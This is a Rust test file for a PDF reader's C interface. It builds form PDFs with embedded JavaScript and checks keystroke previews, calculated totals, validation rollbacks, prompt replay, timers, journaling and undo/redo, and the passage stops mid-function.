//! Document scripts through the C interface: the catalog probe, a session's begin/state/end, and
//! the JSON wire (reader.js_event/1 in, reader.js/1 out): a keystroke preview, a commit that
//! cascades and formats, a validation that rejects and rolls back, prompts answered by replay,
//! and undo/redo resynchronising the shadow.

use reader::*;
use serde_json::Value;
use std::ffi::{CStr, CString};
use std::path::PathBuf;
use std::ptr;

fn action(code: &str) -> String {
    let mut out = String::from("<< /S /JavaScript /JS (");
    for c in code.chars() {
        match c {
            '\\' => out.push_str("\\\\"),
            '(' => out.push_str("\\("),
            ')' => out.push_str("\\)"),
            '\n' => out.push('\n'),
            _ => out.push(c),
        }
    }
    out.push_str(") >>");
    out
}

/// A PDF of `objects` (the first the catalog), with its cross-reference table.
fn pdf(objects: &[String]) -> Vec<u8> {
    let mut out = b"%PDF-1.7\n".to_vec();
    let mut offsets = Vec::new();
    for (i, object) in objects.iter().enumerate() {
        offsets.push(out.len());
        out.extend_from_slice(format!("{} 0 obj\n{object}\nendobj\n", i + 1).as_bytes());
    }
    let xref = out.len();
    out.extend_from_slice(format!("xref\n0 {}\n0000000000 65535 f\r\n", objects.len() + 1).as_bytes());
    for offset in offsets {
        out.extend_from_slice(format!("{offset:010} 00000 n\r\n").as_bytes());
    }
    out.extend_from_slice(format!("trailer\n<< /Size {} /Root 1 0 R >>\nstartxref\n{xref}\n%%EOF\n", objects.len() + 1).as_bytes());
    out
}

/// An invoice: qty and price typed by the user (digits only, at least one), subtotal multiplied
/// without a `var`, total as `AFSimple_Calculate("SUM", …)` formatted as dollars. `/CO` lists
/// subtotal then total. Every field is a widget on page 0.
fn invoice() -> Vec<u8> {
    pdf(&[
        r#"<< /Type /Catalog /Pages 2 0 R /Names << /JavaScript 14 0 R >> /AcroForm << /Fields [5 0 R 6 0 R 7 0 R 8 0 R 9 0 R] /CO [7 0 R 9 0 R] /DA (/Helv 0 Tf 0 g) /DR << /Font << /Helv 10 0 R >> >> >> >>"#.into(),
        r#"<< /Type /Pages /Kids [3 0 R] /Count 1 /MediaBox [0 0 612 792] >>"#.into(),
        r#"<< /Type /Page /Parent 2 0 R /Contents 4 0 R /Annots [5 0 R 6 0 R 7 0 R 8 0 R 9 0 R] >>"#.into(),
        "<< /Length 0 >>\nstream\n\nendstream".into(),
        format!(
            "<< /FT /Tx /T (qty) /V (2) /Type /Annot /Subtype /Widget /Rect [20 700 120 720] /P 3 0 R /DA (/Helv 10 Tf 0 g) /AA << /K {} /V {} /F {} >> >>",
            action(r#"event.rc = /^[0-9]*$/.test(event.change);"#),
            action(r#"event.rc = /^[0-9]+$/.test(event.value);"#),
            action(r#"AFNumber_Format(2, 0, 0, 0, "", false);"#)
        ),
        format!(
            "<< /FT /Tx /T (price) /V (12.345) /Type /Annot /Subtype /Widget /Rect [20 670 120 690] /P 3 0 R /DA (/Helv 10 Tf 0 g) /AA << /K {} /F {} >> >>",
            action(r#"event.rc = /^[0-9.]*$/.test(event.change);"#),
            action(r#"AFNumber_Format(2, 0, 0, 0, "", false);"#)
        ),
        format!("<< /FT /Tx /T (subtotal) /V (0) /Type /Annot /Subtype /Widget /Rect [20 640 120 660] /P 3 0 R /DA (/Helv 10 Tf 0 g) /AA << /C {} >> >>", action(r#"subtotal = num("qty") * num("price"); event.value = subtotal;"#)),
        r#"<< /FT /Tx /T (tax) /V (0) /Type /Annot /Subtype /Widget /Rect [20 610 120 630] /P 3 0 R /DA (/Helv 10 Tf 0 g) >>"#.into(),
        format!(
            "<< /FT /Tx /T (total) /V (0) /Type /Annot /Subtype /Widget /Rect [20 580 220 600] /P 3 0 R /DA (/Helv 10 Tf 0 g) /AA << /C {} /F {} >> >>",
            action(r#"AFSimple_Calculate("SUM", ["subtotal", "tax"]);"#),
            action(r#"AFNumber_Format(2, 0, 2, 0, "$", true);"#)
        ),
        r#"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>"#.into(),
        action(r#"function num(name) { var f = getField(name); var n = f ? f.value : 0; return parseFloat(n) || 0; }"#),
        r#"null"#.into(),
        r#"null"#.into(),
        r#"<< /Names [(init) 11 0 R] >>"#.into(),
    ])
}

/// One field whose calculation asks an alert, then a response, and writes what they answered.
fn prompts() -> Vec<u8> {
    pdf(&[
        r#"<< /Type /Catalog /Pages 2 0 R /AcroForm << /Fields [5 0 R] /DA (/Helv 0 Tf 0 g) /DR << /Font << /Helv 6 0 R >> >> >> >>"#.into(),
        r#"<< /Type /Pages /Kids [3 0 R] /Count 1 /MediaBox [0 0 612 792] >>"#.into(),
        r#"<< /Type /Page /Parent 2 0 R /Contents 4 0 R /Annots [5 0 R] >>"#.into(),
        "<< /Length 0 >>\nstream\n\nendstream".into(),
        format!(
            "<< /FT /Tx /T (result) /V () /Type /Annot /Subtype /Widget /Rect [20 700 220 720] /P 3 0 R /DA (/Helv 10 Tf 0 g) /AA << /C {} >> >>",
            action(r#"var a = app.alert("Continue?", 1, 0, "Confirm"); var r = app.response("Reason?", "Why", "", false); event.value = (a === 1 ? "yes" : "no") + ":" + r;"#)
        ),
        r#"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>"#.into(),
    ])
}

fn blank() -> Vec<u8> {
    pdf(&[
        r#"<< /Type /Catalog /Pages 2 0 R >>"#.into(),
        r#"<< /Type /Pages /Kids [3 0 R] /Count 1 /MediaBox [0 0 612 792] >>"#.into(),
        r#"<< /Type /Page /Parent 2 0 R >>"#.into(),
    ])
}

/// A fixture on disk: an edit session reads the file again, so it stays until the test's folder
/// is removed.
struct Fixture {
    dir: PathBuf,
    path: PathBuf,
}

impl Fixture {
    fn new(name: &str, bytes: &[u8]) -> Fixture {
        let dir = std::env::temp_dir().join(format!("reader-ffi-js-{}-{name}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("form.pdf");
        std::fs::write(&path, bytes).unwrap();
        Fixture { dir, path }
    }

    fn open(&self) -> *mut ReaderDocument {
        let c = CString::new(self.path.to_str().unwrap()).unwrap();
        let mut d = ptr::null_mut();
        assert_eq!(unsafe { reader_open_path(c.as_ptr(), ptr::null(), 0, &mut d) }, ReaderStatus::Ok);
        d
    }
}

impl Drop for Fixture {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.dir);
    }
}

unsafe fn edit(d: *mut ReaderDocument) -> *mut ReaderEdit {
    let mut e = ptr::null_mut();
    assert_eq!(unsafe { reader_edit_begin(d, ptr::null(), 0, ptr::null(), ptr::null(), &mut e) }, ReaderStatus::Ok);
    e
}

/// Fire one event (JSON strings for the event and the answers), returning `reader.js/1`.
unsafe fn fire(e: *mut ReaderEdit, event: &str, answers: Option<&str>) -> Value {
    let ev = CString::new(event).unwrap();
    let an = answers.map(|a| CString::new(a).unwrap());
    let json = unsafe { reader_js_fire(e, ev.as_ptr(), an.as_ref().map_or(ptr::null(), |a| a.as_ptr())) };
    assert!(!json.is_null(), "{}", unsafe { CStr::from_ptr(reader_last_error()) }.to_string_lossy());
    let text = unsafe { CStr::from_ptr(json) }.to_string_lossy().into_owned();
    serde_json::from_str(&text).unwrap_or_else(|e| panic!("{e}: {text}"))
}

fn event(kind: &str) -> String {
    format!(r#"{{"schema":"reader.js_event/1","kind":"{kind}"}}"#)
}

/// A field's value and flags on page 0, as reader_edit_form_fields gives them.
unsafe fn field(e: *const ReaderEdit, name: &str) -> (String, u32) {
    let mut f = ptr::null_mut();
    assert_eq!(unsafe { reader_edit_form_fields(e, 0, &mut f) }, ReaderStatus::Ok);
    let (mut n, mut sn) = (0usize, 0usize);
    let items = unsafe { std::slice::from_raw_parts(reader_fields_items(f, &mut n), n) };
    let strings = unsafe { std::slice::from_raw_parts(reader_fields_strings(f, &mut sn), sn) };
    let text = |off: u32, len: u32| String::from_utf8_lossy(&strings[off as usize..(off + len) as usize]).into_owned();
    let found = items.iter().find(|i| text(i.name_offset, i.name_len) == name).map(|i| (text(i.value_offset, i.value_len), i.flags));
    unsafe { reader_fields_free(f) };
    found.unwrap_or_else(|| panic!("no field {name}"))
}

/// Page 0 at 1x, as RGBX pixels (612x792).
unsafe fn page0(d: *const ReaderDocument) -> Vec<u8> {
    let (w, h) = (612u32, 792u32);
    let mut px = vec![0u8; (w * h * 4) as usize];
    assert_eq!(unsafe { reader_render(d, 0, 1.0, 0, 0, w, h, px.as_mut_ptr(), (w * 4) as usize, px.len(), ptr::null(), READER_RENDER_RGBX, ptr::null_mut()) }, ReaderStatus::Ok);
    px
}

/// How many pixels inside `rect` ([x0 y0 x1 y1], page space) differ between two page renders.
fn differing(a: &[u8], b: &[u8], rect: [f32; 4]) -> usize {
    let mut n = 0;
    for y in rect[1] as usize..rect[3] as usize {
        for x in rect[0] as usize..rect[2] as usize {
            let at = (y * 612 + x) * 4;
            if a[at..at + 4] != b[at..at + 4] {
                n += 1;
            }
        }
    }
    n
}

fn complete(v: &Value) -> bool {
    v["complete"].as_bool().unwrap_or(false)
}

fn pages(v: &Value) -> Vec<u64> {
    v["dirty_pages"].as_array().map(|a| a.iter().filter_map(Value::as_u64).collect()).unwrap_or_default()
}

unsafe fn undo(e: *mut ReaderEdit) {
    let mut st = ReaderEditState::default();
    assert_eq!(unsafe { reader_edit_undo(e, &mut st) }, ReaderStatus::Ok);
}

unsafe fn redo(e: *mut ReaderEdit) {
    let mut st = ReaderEditState::default();
    assert_eq!(unsafe { reader_edit_redo(e, &mut st) }, ReaderStatus::Ok);
}

#[test]
fn the_catalog_probe_is_cheap_and_zero_without_scripts() {
    let scriptless = Fixture::new("blank", &blank());
    unsafe {
        let d = scriptless.open();
        assert_eq!(reader_document_javascript(d), 0);
        reader_close(d);
    }
    let invoiced = Fixture::new("probe", &invoice());
    unsafe {
        let d = invoiced.open();
        let bits = reader_document_javascript(d);
        assert_ne!(bits & READER_JS_HAS_NAMES, 0, "{bits:#x}");
        assert_ne!(bits & READER_JS_HAS_ACROFORM, 0, "{bits:#x}");
        assert_ne!(bits & READER_JS_HAS_CALCULATION_ORDER, 0, "{bits:#x}");
        reader_close(d);
    }
}

#[test]
fn a_keystroke_commits_a_calculated_form_and_a_rejection_rolls_back() {
    let fixture = Fixture::new("invoice", &invoice());
    unsafe {
        let d = fixture.open();
        assert_ne!(reader_document_javascript(d), 0);
        let e = edit(d);
        assert_eq!(reader_js_begin(e, true), 0);
        let state = reader_js_state(e);
        assert_ne!(state & READER_JS_ACTIVE, 0, "{state:#x}");
        assert_ne!(state & READER_JS_ENABLED, 0, "{state:#x}");

        // Open: no open action, but the formatting scripts give the fields their appearances, so
        // page 0 is drawn again.
        let opened = fire(e, &event("open"), None);
        assert!(complete(&opened), "{opened}");
        assert_eq!(pages(&opened), vec![0], "{opened}");

        // A keystroke preview: the keystroke script accepts the digit and the merged text comes
        // back without touching the document.
        let typed = fire(
            e,
            r#"{"schema":"reader.js_event/1","kind":"keystroke","name":"qty","value":"2","change":"5","sel_start":1,"sel_end":1,"commit":false}"#,
            None,
        );
        assert!(complete(&typed), "{typed}");
        assert_eq!(typed["accepted"], true, "{typed}");
        assert_eq!(typed["text"], "25", "{typed}");
        assert_eq!(typed["sel_start"], 2, "{typed}");
        assert_eq!(field(e, "qty").0, "2", "a preview changes nothing");

        // A commit: the subtotal and total calculate, the total formats, one dirty page.
        let committed = fire(
            e,
            r#"{"schema":"reader.js_event/1","kind":"keystroke","name":"qty","value":"100","commit":true}"#,
            None,
        );
        assert!(complete(&committed), "{committed}");
        assert_eq!(committed["accepted"], true, "{committed}");
        assert_eq!(pages(&committed), vec![0], "{committed}");
        assert_eq!(field(e, "qty").0, "100");
        assert_eq!(field(e, "subtotal").0, "1234.5", "subtotal {:?}", field(e, "subtotal").0);
        assert_eq!(field(e, "total").0, "1234.5", "total {:?}", field(e, "total").0);

        // A commit the validation rejects: nothing is written, and the error leaves as an effect.
        let rejected = fire(
            e,
            r#"{"schema":"reader.js_event/1","kind":"keystroke","name":"qty","value":"abc","commit":true}"#,
            None,
        );
        assert!(complete(&rejected), "{rejected}");
        assert_eq!(rejected["accepted"], false, "{rejected}");
        assert!(pages(&rejected).is_empty(), "{rejected}");
        let effects = rejected["effects"].as_array().unwrap();
        assert!(effects.iter().any(|x| x["kind"] == "field_error" && x["field"] == "qty"), "{rejected}");
        assert_eq!(field(e, "qty").0, "100", "a rejection changes nothing");

        // Undo puts the form back as it was; the session resynchronises on the next event, which
        // calculates from the restored values.
        undo(e);
        let after_undo = fire(e, &event("calculate"), None);
        assert!(complete(&after_undo), "{after_undo}");
        assert_eq!(field(e, "qty").0, "2");
        assert_eq!(field(e, "subtotal").0, "24.69", "2 * 12.345");
        assert_eq!(field(e, "total").0, "24.69");

        // A new commit, undone and redone: the session follows the document's history, and the
        // event after the redo calculates from the restored values.
        let again = fire(
            e,
            r#"{"schema":"reader.js_event/1","kind":"keystroke","name":"qty","value":"100","commit":true}"#,
            None,
        );
        assert!(complete(&again), "{again}");
        undo(e);
        redo(e);
        let after_redo = fire(e, &event("calculate"), None);
        assert!(complete(&after_redo), "{after_redo}");
        assert_eq!(field(e, "qty").0, "100");
        assert_eq!(field(e, "subtotal").0, "1234.5");
        assert_eq!(field(e, "total").0, "1234.5");

        reader_js_end(e);
        assert_eq!(reader_js_state(e) & READER_JS_ACTIVE, 0);
        reader_edit_end(e);
        reader_close(d);
    }
}

/// The open scripts' formatting is the document as it opens: not unsaved, not journaled. An edit
/// after it is both, and its journal brings the two back onto the file as it is.
#[test]
fn open_scripts_formatting_is_not_an_unsaved_edit() {
    let fixture = Fixture::new("settle", &invoice());
    let journals = CString::new(fixture.dir.join("journals").to_str().unwrap()).unwrap();
    let begin = |d| {
        let mut e = ptr::null_mut();
        assert_eq!(unsafe { reader_edit_begin(d, ptr::null(), 0, journals.as_ptr(), ptr::null(), &mut e) }, ReaderStatus::Ok);
        e
    };
    let state = |e| {
        let mut st = ReaderEditState::default();
        assert_eq!(unsafe { reader_edit_state(e, &mut st) }, ReaderStatus::Ok);
        st
    };
    unsafe {
        let d = fixture.open();
        let e = begin(d);
        assert_eq!(reader_js_begin(e, true), 0);
        let opened = fire(e, &event("open"), None);
        assert_eq!(pages(&opened), vec![0], "the open scripts formatted the fields: {opened}");
        assert_eq!((state(e).unsaved, state(e).journaled), (0, 0));
        assert!(!fixture.dir.join("journals").read_dir().is_ok_and(|mut r| r.next().is_some()), "nothing journaled");

        fire(e, r#"{"schema":"reader.js_event/1","kind":"keystroke","name":"qty","value":"100","commit":true}"#, None);
        assert_eq!((state(e).unsaved, state(e).journaled), (1, 1));
        reader_edit_end(e);

        // The next session: the edit comes back over the formatting, unsaved, and the open
        // scripts after it don't settle it.
        let e = begin(d);
        assert_eq!(reader_edit_recoverable(e), 2);
        assert_eq!(reader_edit_recover(e, ptr::null_mut()), ReaderStatus::Ok);
        assert_eq!(reader_js_begin(e, true), 0);
        fire(e, &event("open"), None);
        assert_eq!(field(e, "qty").0, "100");
        assert_eq!(state(e).unsaved, 1);
        reader_edit_end(e);
        reader_close(d);
    }
}

/// A page whose open script stamps a field, and whose close script clears it.
fn page_scripts() -> Vec<u8> {
    pdf(&[
        r#"<< /Type /Catalog /Pages 2 0 R /AcroForm << /Fields [5 0 R 7 0 R] /DA (/Helv 0 Tf 0 g) /DR << /Font << /Helv 6 0 R >> >> >> >>"#.into(),
        r#"<< /Type /Pages /Kids [3 0 R] /Count 1 /MediaBox [0 0 612 792] >>"#.into(),
        format!(
            "<< /Type /Page /Parent 2 0 R /Contents 4 0 R /Annots [5 0 R 7 0 R] /AA << /O {} /C {} >> >>",
            action(r#"getField("seen").value = "opened";"#),
            action(r#"getField("seen").value = "";"#)
        ),
        "<< /Length 0 >>\nstream\n\nendstream".into(),
        r#"<< /FT /Tx /T (seen) /V () /Type /Annot /Subtype /Widget /Rect [20 700 220 720] /P 3 0 R /DA (/Helv 10 Tf 0 g) >>"#.into(),
        r#"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>"#.into(),
        r#"<< /FT /Tx /T (name) /V () /Type /Annot /Subtype /Widget /Rect [20 670 220 690] /P 3 0 R /DA (/Helv 10 Tf 0 g) >>"#.into(),
    ])
}

/// A page's open and close scripts run as the reader turns pages, not because the person edited:
/// on a document with nothing unsaved their changes aren't unsaved or journaled either. Once the
/// person has edited, they're recorded with the rest.
#[test]
fn page_scripts_changes_are_not_unsaved_edits() {
    let fixture = Fixture::new("page-scripts", &page_scripts());
    let journals = CString::new(fixture.dir.join("journals").to_str().unwrap()).unwrap();
    let state = |e| {
        let mut st = ReaderEditState::default();
        assert_eq!(unsafe { reader_edit_state(e, &mut st) }, ReaderStatus::Ok);
        st
    };
    let page = |kind: &str| format!(r#"{{"schema":"reader.js_event/1","kind":"{kind}","page":0}}"#);
    unsafe {
        let d = fixture.open();
        let mut e = ptr::null_mut();
        assert_eq!(reader_edit_begin(d, ptr::null(), 0, journals.as_ptr(), ptr::null(), &mut e), ReaderStatus::Ok);
        assert_eq!(reader_js_begin(e, true), 0);
        fire(e, &event("open"), None);
        fire(e, &page("page_open"), None);
        assert_eq!(field(e, "seen").0, "opened");
        fire(e, &page("page_close"), None);
        fire(e, &page("page_open"), None);
        assert_eq!((state(e).unsaved, state(e).journaled), (0, 0));
        assert!(!fixture.dir.join("journals").read_dir().is_ok_and(|mut r| r.next().is_some()), "nothing journaled");

        fire(e, r#"{"schema":"reader.js_event/1","kind":"keystroke","name":"name","value":"Ada","commit":true}"#, None);
        assert_eq!(state(e).unsaved, 1);
        fire(e, &page("page_close"), None);
        assert_eq!(field(e, "seen").0, "");
        assert_eq!((state(e).unsaved, state(e).journaled), (1, 1));
        reader_edit_end(e);
        reader_close(d);
    }
}
#[test]
fn prompts_pause_the_run_and_replay_with_the_answers() {
    let fixture = Fixture::new("prompts", &prompts());
    unsafe {
        let d = fixture.open();
        let e = edit(d);
        assert_eq!(reader_js_begin(e, true), 0);

        // Both prompts wait: the alert answers a placeholder and the script goes on to the response.
        let paused = fire(e, &event("calculate"), None);
        assert!(!complete(&paused), "{paused}");
        let pending = paused["pending"].as_array().unwrap();
        assert_eq!(pending.len(), 2, "{paused}");
        assert_eq!(pending[0]["kind"], "alert");
        assert_eq!(pending[0]["id"], 0);
        assert_eq!(pending[0]["icon"], "warning");
        assert_eq!(pending[0]["message"], "Continue?");
        assert_eq!(pending[0]["title"], "Confirm");
        assert_eq!(pending[1]["kind"], "response");
        assert_eq!(pending[1]["id"], 1);
        assert_eq!(pending[1]["question"], "Reason?");
        assert_eq!(pending[1]["default"], "");
        assert_eq!(field(e, "result").0, "");

        // The alert answered, the response still waits, and nothing is written yet.
        let asked = fire(e, &event("calculate"), Some(r#"{"schema":"reader.js_answers/1","answers":{"0":0}}"#));
        assert!(!complete(&asked), "{asked}");
        let pending = asked["pending"].as_array().unwrap();
        assert_eq!(pending.len(), 1, "{asked}");
        assert_eq!(pending[0]["kind"], "response");
        assert_eq!(pending[0]["question"], "Reason?");
        assert_eq!(field(e, "result").0, "");

        // Both answered: the calculation completes and writes the field, one undo step.
        let done = fire(e, &event("calculate"), Some(r#"{"schema":"reader.js_answers/1","answers":{"0":0,"1":"because"}}"#));
        assert!(complete(&done), "{done}");
        assert_eq!(done["pending"].as_array().unwrap().len(), 0);
        assert_eq!(pages(&done), vec![0]);
        assert_eq!(field(e, "result").0, "yes:because");

        // The next event asks again: answers belong to one event's replay.
        let again = fire(e, &event("calculate"), None);
        assert!(!complete(&again), "{again}");

        reader_js_end(e);
        reader_edit_end(e);
        reader_close(d);
    }
}

#[test]
fn scripts_off_and_ended_sessions_refuse_events() {
    let fixture = Fixture::new("off", &invoice());
    unsafe {
        let d = fixture.open();
        let e = edit(d);
        // A session with no reader_js_begin refuses scripts.
        assert!(reader_js_fire(e, CString::new(event("open")).unwrap().as_ptr(), ptr::null()).is_null());
        assert!(!CStr::from_ptr(reader_last_error()).to_bytes().is_empty());

        assert_eq!(reader_js_begin(e, true), 0);
        assert_ne!(reader_js_state(e) & READER_JS_ACTIVE, 0);
        // Begun without scripts: the VM goes, and the state says so.
        assert_eq!(reader_js_begin(e, false), 0);
        assert_eq!(reader_js_state(e) & READER_JS_ACTIVE, 0);
        assert_eq!(reader_js_state(e) & READER_JS_ENABLED, 0);

        // End on an active session runs /AA /WC (none here) and drops it; further events fail.
        assert_eq!(reader_js_begin(e, true), 0);
        let opened = fire(e, &event("open"), None);
        assert!(complete(&opened), "{opened}");
        reader_js_end(e);
        assert_eq!(reader_js_state(e), 0);
        assert!(reader_js_fire(e, CString::new(event("open")).unwrap().as_ptr(), ptr::null()).is_null());

        // Null handles are no-ops, never a crash.
        reader_js_end(ptr::null_mut());
        assert_eq!(reader_js_state(ptr::null()), 0);
        assert_eq!(reader_document_javascript(ptr::null()), 0);
        reader_edit_end(e);
        reader_close(d);
    }
}

#[test]
fn field_flags_say_which_scripts_a_widget_carries() {
    let fixture = Fixture::new("flags", &invoice());
    unsafe {
        let d = fixture.open();
        let e = edit(d);
        let (_, qty) = field(e, "qty");
        assert_ne!(qty & READER_FIELD_JS_KEYSTROKE, 0, "{qty:#x}");
        assert_ne!(qty & READER_FIELD_JS_VALIDATE, 0, "{qty:#x}");
        assert_ne!(qty & READER_FIELD_JS_FORMAT, 0, "{qty:#x}");
        assert_eq!(qty & READER_FIELD_JS_CALCULATE, 0, "{qty:#x}");
        assert_eq!(qty & READER_FIELD_PUSHBUTTON, 0, "{qty:#x}");
        assert_ne!(qty & READER_FIELD_HAS_ACTION, 0, "{qty:#x}");
        let (_, subtotal) = field(e, "subtotal");
        assert_ne!(subtotal & READER_FIELD_JS_CALCULATE, 0, "{subtotal:#x}");
        assert_eq!(subtotal & READER_FIELD_JS_KEYSTROKE, 0, "{subtotal:#x}");
        reader_edit_end(e);
        reader_close(d);
    }
}

#[test]
fn a_reset_puts_a_field_back_and_the_print_copy_keeps_no_scripts() {
    let fixture = Fixture::new("reset", &invoice());
    unsafe {
        let d = fixture.open();
        let e = edit(d);
        assert_eq!(reader_js_begin(e, true), 0);
        let typed = fire(e, r#"{"schema":"reader.js_event/1","kind":"keystroke","name":"qty","value":"5","commit":true}"#, None);
        assert!(complete(&typed), "{typed}");
        let filled = field(e, "qty").0;
        // A ResetForm's reset of one field (the phones fire it once it's confirmed): one step, the
        // totals worked out again, and the armed timers listed (none).
        let reset = fire(e, r#"{"schema":"reader.js_event/1","kind":"reset","fields":["qty"]}"#, None);
        assert!(complete(&reset), "{reset}");
        assert_ne!(field(e, "qty").0, filled, "{reset}");
        assert_eq!(reset["timers"], Value::Array(Vec::new()), "{reset}");

        // What a scripted document prints: a PDF with no form, actions or scripts left in it.
        let out = fixture.dir.join("print.pdf");
        let path = CString::new(out.to_str().unwrap()).unwrap();
        assert_eq!(reader_edit_print_copy(e, path.as_ptr()), ReaderStatus::Ok);
        let mut printed = ptr::null_mut();
        assert_eq!(reader_open_path(path.as_ptr(), ptr::null(), 0, &mut printed), ReaderStatus::Ok);
        assert_eq!(reader_document_javascript(printed), 0);
        reader_close(printed);
        reader_edit_end(e);
        reader_close(d);
    }
}

fn ticking_clock() -> Vec<u8> {
    pdf(&[
        r#"<< /Type /Catalog /Pages 2 0 R /Names << /JavaScript 8 0 R >> /AcroForm << /Fields [5 0 R 6 0 R] /DA (/Helv 0 Tf 0 g) /DR << /Font << /Helv 7 0 R >> >> >> >>"#.into(),
        r#"<< /Type /Pages /Kids [3 0 R] /Count 1 /MediaBox [0 0 612 792] >>"#.into(),
        r#"<< /Type /Page /Parent 2 0 R /Contents 4 0 R /Annots [5 0 R 6 0 R] >>"#.into(),
        "<< /Length 0 >>\nstream\n\nendstream".into(),
        r#"<< /FT /Tx /T (clock) /V (0) /Type /Annot /Subtype /Widget /Rect [20 700 120 720] /P 3 0 R /DA (/Helv 10 Tf 0 g) >>"#.into(),
        r#"<< /FT /Tx /T (note) /V () /Type /Annot /Subtype /Widget /Rect [20 670 220 690] /P 3 0 R /DA (/Helv 10 Tf 0 g) >>"#.into(),
        r#"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>"#.into(),
        r#"<< /Names [(init) 9 0 R] >>"#.into(),
        action(r#"var ticks = 0; app.setInterval(function () { ticks++; var f = getField("clock"); if (f) f.value = String(ticks); }, 500);"#),
    ])
}

#[test]
fn timer_ticks_update_fields_without_creating_undo_steps() {
    let fixture = Fixture::new("timer-undo", &ticking_clock());
    unsafe {
        let d = fixture.open();
        let e = edit(d);
        assert_eq!(reader_js_begin(e, true), 0);
        let opened = fire(e, r#"{"schema":"reader.js_event/1","kind":"open"}"#, None);
        assert!(complete(&opened), "{opened}");
        let timer_id = opened["timers"][0]["id"].as_u64().expect("armed interval timer");

        // Firing the timer several times updates the live field without creating undo steps.
        let mut st = std::mem::zeroed::<ReaderEditState>();
        for expected in 1..=3 {
            let ticked = fire(e, &format!(r#"{{"schema":"reader.js_event/1","kind":"timer","id":{timer_id}}}"#), None);
            assert!(complete(&ticked), "{ticked}");
            assert_eq!(field(e, "clock").0, expected.to_string());
            assert_eq!(reader_edit_state(e, &mut st), ReaderStatus::Ok);
            assert_eq!(st.can_undo, 0, "timer tick {expected} must not push an undo step");
        }

        // The ticks are drawn before any user edit: the document as edited draws the value the
        // timer wrote (3) in the clock's box, where the document opened draws 0, and nothing else
        // on the page moved.
        let mut shown = ptr::null_mut();
        assert_eq!(reader_edit_document(e, &mut shown), ReaderStatus::Ok);
        let (opened, edited) = (page0(d), page0(shown));
        let clock = [20.0, 72.0, 120.0, 92.0];
        assert!(differing(&opened, &edited, clock) > 20, "the timer's write must be drawn without a recorded edit");
        assert_eq!(differing(&opened, &edited, [20.0, 102.0, 220.0, 122.0]), 0, "only the field the timer wrote changed");
        reader_close(shown);

        // One user edit, followed by more timer ticks, must still undo in a single step and keep redo intact.
        let typed = fire(e, r#"{"schema":"reader.js_event/1","kind":"keystroke","name":"note","value":"hi","commit":true}"#, None);
        assert!(complete(&typed), "{typed}");
        assert_eq!(field(e, "note").0, "hi");
        for expected in 4..=5 {
            let ticked = fire(e, &format!(r#"{{"schema":"reader.js_event/1","kind":"timer","id":{timer_id}}}"#), None);
            assert!(complete(&ticked), "{ticked}");
            assert_eq!(field(e, "clock").0, expected.to_string());
        }
        assert_eq!(reader_edit_undo(e, &mut st), ReaderStatus::Ok);
        assert_eq!(field(e, "note").0, "", "one undo must take back the user edit directly");
        assert_eq!(reader_edit_state(e, &mut st), ReaderStatus::Ok);
        assert_eq!(st.can_undo, 0, "no extra undo steps left from timer ticks");
        assert_ne!(st.can_redo, 0);

        // A timer tick while redo is available must not wipe the redo stack.
        let ticked = fire(e, &format!(r#"{{"schema":"reader.js_event/1","kind":"timer","id":{timer_id}}}"#), None);
        assert!(complete(&ticked), "{ticked}");
        assert_eq!(reader_edit_state(e, &mut st), ReaderStatus::Ok);
        assert_ne!(st.can_redo, 0, "timer tick must not clear redo");

        reader_edit_end(e);
        reader_close(d);
    }
}

/// A form whose page open script is `open` and whose push button's Mouse Up is `up`; the
/// button's Focus, Blur, Mouse Enter and Mouse Exit and the document's Will Print each write
/// `seen` too. `name` is typed by the person.
fn scripted(open: &str, up: &str) -> Vec<u8> {
    pdf(&[
        format!(
            "<< /Type /Catalog /Pages 2 0 R /AcroForm << /Fields [5 0 R 6 0 R 7 0 R] /DA (/Helv 0 Tf 0 g) /DR << /Font << /Helv 8 0 R >> >> >> /AA << /WP {} >> >>",
            action(r#"getField("seen").value = "printing";"#)
        ),
        r#"<< /Type /Pages /Kids [3 0 R] /Count 1 /MediaBox [0 0 612 792] >>"#.into(),
        format!("<< /Type /Page /Parent 2 0 R /Contents 4 0 R /Annots [5 0 R 6 0 R 7 0 R] /AA << /O {} >> >>", action(open)),
        "<< /Length 0 >>\nstream\n\nendstream".into(),
        r#"<< /FT /Tx /T (name) /V () /Type /Annot /Subtype /Widget /Rect [20 700 220 720] /P 3 0 R /DA (/Helv 10 Tf 0 g) >>"#.into(),
        r#"<< /FT /Tx /T (seen) /V () /Type /Annot /Subtype /Widget /Rect [20 670 220 690] /P 3 0 R /DA (/Helv 10 Tf 0 g) >>"#.into(),
        format!(
            "<< /FT /Btn /Ff 65536 /T (btn) /Type /Annot /Subtype /Widget /Rect [20 640 120 660] /P 3 0 R /AA << /U {} /Fo {} /Bl {} /E {} /X {} >> >>",
            action(up),
            action(r#"getField("seen").value = "focus";"#),
            action(r#"getField("seen").value = "blur";"#),
            action(r#"getField("seen").value = "enter";"#),
            action(r#"getField("seen").value = "exit";"#)
        ),
        r#"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>"#.into(),
    ])
}

/// A session on `fixture` with scripts on, journaled in its folder.
unsafe fn scripted_session(fixture: &Fixture) -> (*mut ReaderDocument, *mut ReaderEdit) {
    let journals = CString::new(fixture.dir.join("journals").to_str().unwrap()).unwrap();
    let d = fixture.open();
    let mut e = ptr::null_mut();
    assert_eq!(unsafe { reader_edit_begin(d, ptr::null(), 0, journals.as_ptr(), ptr::null(), &mut e) }, ReaderStatus::Ok);
    assert_eq!(unsafe { reader_js_begin(e, true) }, 0);
    (d, e)
}

/// `unsaved` and `journaled`, and whether a journal with edits is on disk.
unsafe fn kept(fixture: &Fixture, e: *const ReaderEdit) -> (u32, u32, bool) {
    let mut st = ReaderEditState::default();
    assert_eq!(unsafe { reader_edit_state(e, &mut st) }, ReaderStatus::Ok);
    let dir = CString::new(fixture.dir.join("journals").to_str().unwrap()).unwrap();
    let mut s = ptr::null_mut();
    assert_eq!(unsafe { reader_journals(dir.as_ptr(), &mut s) }, ReaderStatus::Ok);
    let mut n = 0;
